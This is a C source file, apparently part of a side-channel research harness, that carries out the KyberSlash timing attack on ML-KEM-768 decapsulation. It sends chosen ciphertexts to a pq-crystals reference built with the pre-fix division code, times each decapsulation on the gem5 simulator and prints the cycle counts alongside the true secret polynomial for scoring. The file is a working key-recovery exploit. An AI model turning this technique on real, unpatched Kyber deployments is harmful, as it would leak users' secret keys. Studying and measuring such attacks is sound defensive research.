// KyberSlash timing attack on ML-KEM-768 decapsulation (beads fpga-3qk.6).
//
// The victim is the pq-crystals reference, built either as pinned (fixed: compression by
// multiply-and-shift) or with poly.c / polyvec.c from the commit before the KyberSlash fix
// (bc8e640^, Dec 2023), where poly_tomsg computes ((2t + q/2) / q) & 1 and GCC emits divw. On
// gem5 with --div early-out, a divide takes one cycle per quotient bit, so its time depends on
// the decrypted coefficient t.
//
// Chosen ciphertexts (the attacker needs only the public key's format): u = (c x^0, 0, 0), so
// the decrypted polynomial is w_i = v_i - c s_i mod q, with s the first secret polynomial.
// v_i = 1248 for the target coefficient, 624 for all others. With |c s| <= 2 * 65:
//   - every other w_j stays in [494, 754]: message bit 0 and divide dividend 2 w_j + 1664 in
//     (2048, 4096], so the same divide time, whatever s_j is;
//   - the target w_i stays in [1118, 1378]: message bit 1 whatever s_i is, but its dividend
//     crosses 4096 (one more quotient bit) exactly when w_i >= 1217.
// So the decrypted message, and with it the whole re-encryption, is the same for every s_i,
// and the only s_i-dependent cost left is one divide's extra cycle. Four queries per target,
// c = 65, 20, -65, -20, are "short" exactly when s_i >= 1, s_i >= 2, s_i <= -1, s_i <= -2.
// The program checks every query's decrypted message (outside the timed region).
//
// Output: "C <query> <c>" for the four c values, "T <coefficient> <query> <cycles>" per
// decapsulation (timed with rdcycle), and "SECRET" with the true s (centered) for scoring
// (it is re-derived from the key generation coins, as the harness knows them; the attacker
// never reads it).
//
// Usage: kyberslash [coefficients=256] [repeats=1]
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "indcpa.h"
#include "kem.h"
#include "params.h"
#include "poly.h"
#include "polyvec.h"
#include "symmetric.h"

static uint64_t cycles(void) {
#if defined(__riscv)
    uint64_t c;
    __asm__ volatile("rdcycle %0" : "=r"(c));
    return c;
#else
    return 0;  // native runs only check the queries
#endif
}

// deterministic randombytes (the harness replaces the reference's /dev/urandom one)
static uint64_t g_ctr = 0x5810cafe5810cafeULL;
void randombytes(uint8_t *out, size_t outlen) {
    for (size_t i = 0; i < outlen; i++) {
        g_ctr = g_ctr * 6364136223846793005ULL + 1442695040888963407ULL;
        out[i] = (uint8_t)(g_ctr >> 56);
    }
}

static const int16_t kV_TARGET = 1248, kV_OTHER = 624;
static const int16_t kC[4] = {65, 20, -65, -20};

static int16_t decompress10(unsigned cu) { return (int16_t)(((uint32_t)cu * KYBER_Q + 512) >> 10); }

// The ciphertext for target coefficient i and query value c
static void build_ct(uint8_t ct[KYBER_CIPHERTEXTBYTES], int i, int16_t c) {
    polyvec u;
    poly v;
    memset(&u, 0, sizeof u);
    memset(&v, 0, sizeof v);
    u.vec[0].coeffs[0] = (int16_t)((c + KYBER_Q) % KYBER_Q);
    for (int j = 0; j < KYBER_N; j++) v.coeffs[j] = j == i ? kV_TARGET : kV_OTHER;
    polyvec_compress(ct, &u);
    poly_compress(ct + KYBER_POLYVECCOMPRESSEDBYTES, &v);
}

int main(int argc, char **argv) {
    const int ncoef = argc > 1 ? atoi(argv[1]) : KYBER_N;
    const int repeats = argc > 2 ? atoi(argv[2]) : 1;
    static uint8_t pk[KYBER_PUBLICKEYBYTES], sk[KYBER_SECRETKEYBYTES], ct[KYBER_CIPHERTEXTBYTES];
    uint8_t ss[KYBER_SSBYTES], m[KYBER_INDCPA_MSGBYTES], coins[2 * KYBER_SYMBYTES];

    randombytes(coins, sizeof coins);
    crypto_kem_keypair_derand(pk, sk, coins);

    // Every query value must survive compression exactly (u is 10-bit compressed)
    for (int q = 0; q < 4; q++) {
        const unsigned want = (unsigned)((kC[q] + KYBER_Q) % KYBER_Q);
        int ok = 0;
        for (unsigned cu = 0; cu < 1024; cu++) ok |= (unsigned)decompress10(cu) == want;
        if (!ok) {
            fprintf(stderr, "c = %d is not a decompressed 10-bit value\n", kC[q]);
            return 1;
        }
        printf("C %d %d\n", q, kC[q]);
    }

    // Times are printed at the end: printf between decapsulations (buffer, write syscall)
    // disturbs the caches enough to shift the next ones by ~100 cycles
    uint64_t *times = malloc(sizeof(uint64_t) * (size_t)ncoef * 4 * (size_t)repeats);
    if (!times) return 1;
    memset(times, 0, sizeof(uint64_t) * (size_t)ncoef * 4 * (size_t)repeats);  // first-touch faults
    // The measurement loop starts with a dry run of coefficient 0 (i = -1), timed and discarded:
    // otherwise the loop's own code is cold in the I-cache on the first query (+80 cycles)
    for (int i = -1; i < ncoef; i++) {
        for (int q = 0; q < 4; q++) {
            build_ct(ct, i < 0 ? 0 : i, kC[q]);
            // the query must decrypt to the designed message: bit i set, all others clear
            indcpa_dec(m, ct, sk);
            for (int b = 0; b < KYBER_N; b++)
                if (((m[b / 8] >> (b % 8)) & 1) != (b == (i < 0 ? 0 : i))) {
                    fprintf(stderr, "coefficient %d query %d: message bit %d is wrong\n", i, q, b);
                    return 1;
                }
            // Two untimed decapsulations of the same ciphertext first: the checks above leave
            // cache and branch-predictor state that would otherwise add up to +-20 cycles of
            // jitter (one was not always enough). A real attacker averages repeated queries
            // instead; scripts/kyberslash.py --jitter estimates how many.
            crypto_kem_dec(ss, ct, sk);
            crypto_kem_dec(ss, ct, sk);
            for (int r = 0; r < repeats; r++) {
                const uint64_t t0 = cycles();
                crypto_kem_dec(ss, ct, sk);
                const uint64_t t1 = cycles();
                if (i >= 0) times[((size_t)i * 4 + (size_t)q) * (size_t)repeats + (size_t)r] = t1 - t0;
            }
        }
    }

    for (int i = 0; i < ncoef; i++)
        for (int q = 0; q < 4; q++)
            for (int r = 0; r < repeats; r++)
                printf("T %d %d %llu\n", i, q,
                       (unsigned long long)times[((size_t)i * 4 + (size_t)q) * (size_t)repeats + (size_t)r]);
    free(times);

    // Ground truth for scoring: s as indcpa_keypair_derand draws it from the first coins
    uint8_t buf[2 * KYBER_SYMBYTES];
    poly s;
    memcpy(buf, coins, KYBER_SYMBYTES);
    buf[KYBER_SYMBYTES] = KYBER_K;
    hash_g(buf, buf, KYBER_SYMBYTES + 1);
    poly_getnoise_eta1(&s, buf + KYBER_SYMBYTES, 0);
    // ... and it must be the key's: its NTT is the first polynomial of s_hat in sk
    poly s_hat, stored;
    s_hat = s;
    poly_ntt(&s_hat);
    poly_frombytes(&stored, sk);
    for (int i = 0; i < KYBER_N; i++)
        if (((s_hat.coeffs[i] - stored.coeffs[i]) % KYBER_Q + KYBER_Q) % KYBER_Q) {
            fprintf(stderr, "re-derived s does not match the secret key\n");
            return 1;
        }
    printf("SECRET");
    for (int i = 0; i < KYBER_N; i++) printf(" %d", s.coeffs[i]);
    printf("\n");
    return 0;
}
